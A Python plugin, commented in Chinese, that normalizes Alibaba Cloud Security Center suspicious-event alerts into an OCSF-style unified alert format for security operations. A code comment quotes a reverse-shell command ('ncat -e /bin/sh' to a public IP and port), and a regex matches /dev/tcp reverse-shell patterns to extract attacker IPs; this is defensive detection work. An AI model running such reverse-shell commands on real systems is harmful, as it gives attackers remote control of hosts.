"""
阿里云安全中心 (Alibaba Cloud Security Center) 告警归一化插件
适配阿里云云安全中心API返回的SuspEvents格式
"""

from __future__ import annotations

import re
from datetime import datetime, timezone
from typing import List, Optional

from src.core.models import (
    MITREAttack, OCSFClassUid, OCSFDevice, OCSFEndpoint,
    OCSFMetadata, OCSFProcess, OCSFSeverityId, OCSFUser,
    UnifiedAlert,
)
from src.normalizer.base import AlertNormalizerPlugin


class AliCloudSecPlugin(AlertNormalizerPlugin):
    """阿里云安全中心告警归一化插件"""

    @property
    def source_type(self) -> str:
        return "ali_cloud_sec"

    @property
    def supported_formats(self) -> List[str]:
        return ["json"]

    @property
    def description(self) -> str:
        return "阿里云安全中心 (Alibaba Cloud Security Center) SuspEvents normalizer"

    def can_handle(self, raw_alert: dict) -> bool:
        """检测阿里云安全中心告警格式"""
        # 顶层结构: SuspEvents/AlarmEventName/DataSource=aegis_*
        if "SuspEvents" in raw_alert:
            return True
        if "AlarmEventName" in raw_alert and "DataSource" in raw_alert:
            return True
        if "AlarmEventName" in raw_alert and "Details" in raw_alert:
            return True
        return False

    def normalize(self, raw_alert: dict, tenant_id: str = "default",
                  scenario: str = "public_cloud") -> UnifiedAlert:
        """将阿里云安全中心告警转为OCSF格式"""

        # 处理顶层包装: 如果是API返回的完整结构, 取第一条SuspEvent
        event = raw_alert
        if "SuspEvents" in raw_alert:
            events = raw_alert.get("SuspEvents", [])
            if not events:
                # 尝试作为单事件处理
                event = raw_alert
            else:
                event = events[0]

        alert = UnifiedAlert()
        alert.tenant_id = tenant_id
        alert.scenario = scenario
        alert.class_uid = OCSFClassUid.DETECTION_FINDING
        alert.raw_event = raw_alert

        # 解析Details键值对为字典
        details = self._parse_details(event.get("Details", []))

        # Metadata
        alert.metadata = OCSFMetadata(
            uid=alert.alert_id,
            product_name="阿里云安全中心",
            product_vendor="Alibaba Cloud",
            product_version=event.get("SaleVersion", ""),
        )

        # Finding Info
        alert.finding_uid = str(event.get("Id", event.get("SecurityEventIds", "")))
        alert.finding_title = (
            event.get("AlarmEventNameDisplay") or
            event.get("AlarmEventName") or
            event.get("Name", "Unknown Alert")
        )
        alert.finding_desc = event.get("Desc", "")
        alert.message = alert.finding_title
        alert.finding_types = [
            event.get("AlarmEventTypeDisplay") or
            event.get("AlarmEventType", "unknown")
        ]

        # Time
        time_str = event.get("OccurrenceTime") or event.get("LastTime")
        ts = event.get("OccurrenceTimeStamp") or event.get("LastTimeStamp")
        if ts and isinstance(ts, (int, float)):
            # 阿里云时间戳是毫秒
            alert.time = datetime.fromtimestamp(ts / 1000, tz=timezone.utc)
        elif time_str:
            alert.time = self._parse_time(time_str)
        else:
            alert.time = datetime.now(timezone.utc)

        # Severity
        alert.severity_id, alert.severity = self._map_level(event.get("Level", ""))

        # Device (阿里云ECS实例)
        alert.device = OCSFDevice(
            name=event.get("InstanceName", ""),
            ip=event.get("IntranetIp", ""),
            uid=event.get("InstanceId", ""),
            type="vm",
            os_name="Linux",
        )

        # Network
        internet_ip = event.get("InternetIp", "")
        intranet_ip = event.get("IntranetIp", "")
        if internet_ip:
            alert.src_endpoint = OCSFEndpoint(ip=intranet_ip)

        # 从命令行中提取外连IP和端口
        cmdline = details.get("cmdline", "")
        remote_ip, remote_port = self._extract_remote_from_cmdline(cmdline)
        if remote_ip:
            alert.dst_endpoint = OCSFEndpoint(ip=remote_ip, port=remote_port)
            if remote_ip not in alert.ioc_list:
                alert.ioc_list.append(remote_ip)

        # Process
        pid_str = details.get("pid", "")
        ppid_str = details.get("ppid", "")
        alert.process = OCSFProcess(
            name=self._extract_process_name(details.get("process_path", "")),
            pid=int(pid_str) if pid_str.isdigit() else None,
            cmd_line=cmdline,
            file_path=details.get("process_path", ""),
            user_name=details.get("username", ""),
        )

        # Parent Process
        parent_cmdline = details.get("pcmdline", "")
        parent_path = details.get("ppexe", "")
        if parent_cmdline or parent_path:
            alert.process.parent = OCSFProcess(
                name=self._extract_process_name(parent_path),
                pid=int(ppid_str) if ppid_str.isdigit() else None,
                cmd_line=parent_cmdline,
                file_path=parent_path,
            )

        # User
        alert.user = OCSFUser(
            name=details.get("username", ""),
            type="System" if details.get("username") == "root" else "User",
        )

        # MITRE ATT&CK
        # 从Details中提取
        matrix_id = details.get("matrix_id", "")
        if matrix_id:
            tactic_items = event.get("TacticItems", [])
            tactic_id = ""
            tactic_name = ""
            if tactic_items:
                tactic_id = tactic_items[0].get("TacticId", "")
                tactic_name = tactic_items[0].get("TacticDisplayName", "")

            alert.add_mitre_mapping(
                tactic_id=tactic_id,
                tactic_name=tactic_name,
                technique_id=matrix_id.split(".")[0] if "." in matrix_id else matrix_id,
                technique_name="",
                sub_technique_id=matrix_id if "." in matrix_id else "",
                sub_technique_name="",
            )

        # Stages/Tags
        stages_str = event.get("Stages", "")
        if stages_str:
            try:
                import json
                stages = json.loads(stages_str)
                if isinstance(stages, list):
                    alert.tags.extend(stages)
            except Exception:
                alert.tags.append(stages_str)

        alert.tags.append(event.get("EventSubType", ""))

        # Threat info
        alert.threat_name = event.get("AlarmEventNameDisplay", event.get("Name", ""))
        alert.threat_type = event.get("AlarmEventType", "")

        # 将描述和建议存入extensions
        alert.extensions = {
            "ali_desc": event.get("Desc", ""),
            "ali_advice": details.get("advice", ""),
            "ali_detail": details.get("detail", ""),
            "ali_reason": details.get("reason", ""),
            "ali_detect_from": details.get("detect_from", ""),
            "ali_proc_chain": details.get("proc_chain", ""),
            "ali_instance_id": event.get("InstanceId", ""),
            "ali_internet_ip": internet_ip,
            "ali_event_id": event.get("Id"),
            "ali_uuid": event.get("Uuid", ""),
        }

        return alert

    def _parse_details(self, details_list: list) -> dict:
        """
        解析阿里云的Details数组为扁平字典。

        Details格式: [{"Name": "${suspicious.property.xxx}", "Value": "..."}, ...]
        提取Name中的最后一段作为key。
        """
        result = {}
        if not isinstance(details_list, list):
            return result

        for item in details_list:
            if not isinstance(item, dict):
                continue
            name = item.get("Name", "")
            value = item.get("Value", item.get("ValueDisplay", ""))

            # 从 ${suspicious.property.cmdline} 提取 cmdline
            # 从 ${suspicious.event.illustrate.advice} 提取 advice
            key = name.split(".")[-1].rstrip("}")
            if key:
                # 清理value中的多余空白
                if isinstance(value, str):
                    value = value.strip()
                result[key] = value

        return result

    def _extract_remote_from_cmdline(self, cmdline: str) -> tuple:
        """从命令行中提取远程IP和端口"""
        if not cmdline:
            return None, None

        # 匹配模式: IP PORT (如 ncat -e /bin/sh 81.70.198.9 12345)
        ip_port_pattern = r'(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s+(\d{1,5})'
        match = re.search(ip_port_pattern, cmdline)
        if match:
            ip = match.group(1)
            port = int(match.group(2))
            # 排除私有IP
            if not ip.startswith(("10.", "192.168.", "172.16.", "172.17.",
                                  "172.18.", "172.19.", "172.2", "172.3")):
                return ip, port

        # 匹配 /dev/tcp/IP/PORT
        tcp_pattern = r'/dev/tcp/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/(\d+)'
        match = re.search(tcp_pattern, cmdline)
        if match:
            return match.group(1), int(match.group(2))

        return None, None

    def _extract_process_name(self, path: str) -> str:
        """从路径中提取进程名"""
        if not path:
            return ""
        return path.rsplit("/", 1)[-1]

    def _map_level(self, level: str) -> tuple:
        """映射阿里云Level到OCSF"""
        level_map = {
            "serious": (OCSFSeverityId.CRITICAL, "Critical"),
            "suspicious": (OCSFSeverityId.HIGH, "High"),
            "remind": (OCSFSeverityId.MEDIUM, "Medium"),
        }
        return level_map.get(level.lower(), (OCSFSeverityId.UNKNOWN, "Unknown"))

    def _parse_time(self, time_str: str) -> datetime:
        """解析时间字符串"""
        formats = [
            "%Y-%m-%d %H:%M:%S",
            "%Y-%m-%dT%H:%M:%SZ",
            "%Y-%m-%dT%H:%M:%S.%fZ",
        ]
        for fmt in formats:
            try:
                dt = datetime.strptime(time_str, fmt)
                return dt.replace(tzinfo=timezone.utc)
            except ValueError:
                continue
        return datetime.now(timezone.utc)


def create_plugin() -> AliCloudSecPlugin:
    """插件工厂函数"""
    return AliCloudSecPlugin()
